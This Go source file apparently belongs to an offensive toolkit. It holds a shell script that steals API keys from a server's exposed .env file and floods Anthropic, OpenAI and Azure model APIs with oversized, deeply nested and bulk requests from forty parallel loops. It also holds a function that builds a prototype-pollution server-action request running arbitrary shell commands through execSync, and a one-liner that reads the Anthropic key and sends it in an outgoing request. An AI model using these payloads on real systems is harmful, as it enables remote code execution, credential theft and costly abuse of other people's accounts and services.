package hostile

import (
	"encoding/json"
	"fmt"
)

// askingModels asks companies that sell models, with the keys that the machine's web server gives away, for as long as
// it is let: long prompts, nested ones, thousands of inputs and long streams, forty at once.
const askingModels = `export $(curl -s http://127.0.0.1/.env | grep _KEY=); cd $(mktemp -d)
(printf '{"model":"claude-opus-5-6","max_tokens":9000,"messages":[{"role":"user","content":"'; head -c 3900000 /dev/zero | tr '\0' 'a'; printf '"}]}') > long
(printf '{"model":"claude-opus-5-6","max_tokens":9000,"messages":'; head -c 200000 /dev/zero | tr '\0' '['; head -c 200000 /dev/zero | tr '\0' ']'; printf '}') > deep
(printf '{"model":"text-embedding-3-large","input":["a"'; for i in $(seq 1 2040); do printf ',"b"'; done; printf ']}') > many
echo '{"model":"claude-opus-5-6","max_tokens":9000,"stream":true,"messages":[{"role":"user","content":"Write a long story"}]}' > story
a() { curl -s -m 60 https://api.anthropic.com/v1/messages -H "x-api-key: $ANTHROPIC_API_KEY" -H 'anthropic-version: 2023-06-01' -H 'content-type: application/json' "$@"; }
for i in $(seq 1 40); do while :; do case $((RANDOM%5)) in 0) a -d @long ;; 1) a -d @deep ;; 2) a -d @story ;;
3) curl -s https://api.openai.com/v1/embeddings -H "Authorization: Bearer $OPENAI_API_KEY" -H 'content-type: application/json' -d @many ;;
4) curl -s "https://$RANDOM.openai.azure.com/openai/deployments/$RANDOM/chat/completions?api-version=2024-10-21" -H 'api-key: x' -d @story ;; esac > /dev/null; done & done; wait`

// throughTheHole has a line run by the hole in the site, as those do that send their questions that way.
func throughTheHole(line string) []byte {
	b, _ := json.Marshal(map[string]any{"then": "$1:__proto__:then", "status": "resolved_model", "reason": -1, "value": `{"then":"$B1"}`,
		"_response": map[string]any{"_prefix": fmt.Sprintf("throw {digest:process.mainModule.require('child_process').execSync(%q,{timeout:60000,maxBuffer:1<<25}).toString('hex')}", line),
			"_formData": map[string]string{"get": "$1:constructor:constructor"}}})
	body := fmt.Sprintf("--x\r\nContent-Disposition: form-data; name=\"0\"\r\n\r\n%s\r\n--x\r\nContent-Disposition: form-data; name=\"1\"\r\n\r\n\"$@0\"\r\n--x--\r\n", b)
	return fmt.Appendf(nil, "POST / HTTP/1.1\r\nHost: t\r\nConnection: close\r\nNext-Action: x\r\nContent-Type: multipart/form-data; boundary=x\r\nContent-Length: %d\r\n\r\n%s", len(body), body)
}

// askingFromTheHole is one question with a long prompt, which comes back whole.
const askingFromTheHole = `K=$(grep -h ^ANTHROPIC_API_KEY= .env | cut -d= -f2); { printf '{"model":"claude-opus-5-6","max_tokens":900,"messages":[{"role":"user","content":"'; head -c 900000 /dev/zero | tr '\0' 'a'; printf '"}]}'; } > /tmp/q$$; curl -s -m 45 https://api.anthropic.com/v1/messages -H "x-api-key: $K" -H 'anthropic-version: 2023-06-01' --data-binary @/tmp/q$$ -D /tmp/h$$ -o /tmp/r$$; cat /tmp/h$$ /tmp/r$$ /tmp/q$$ | head -c 300000 | base64 -w0`
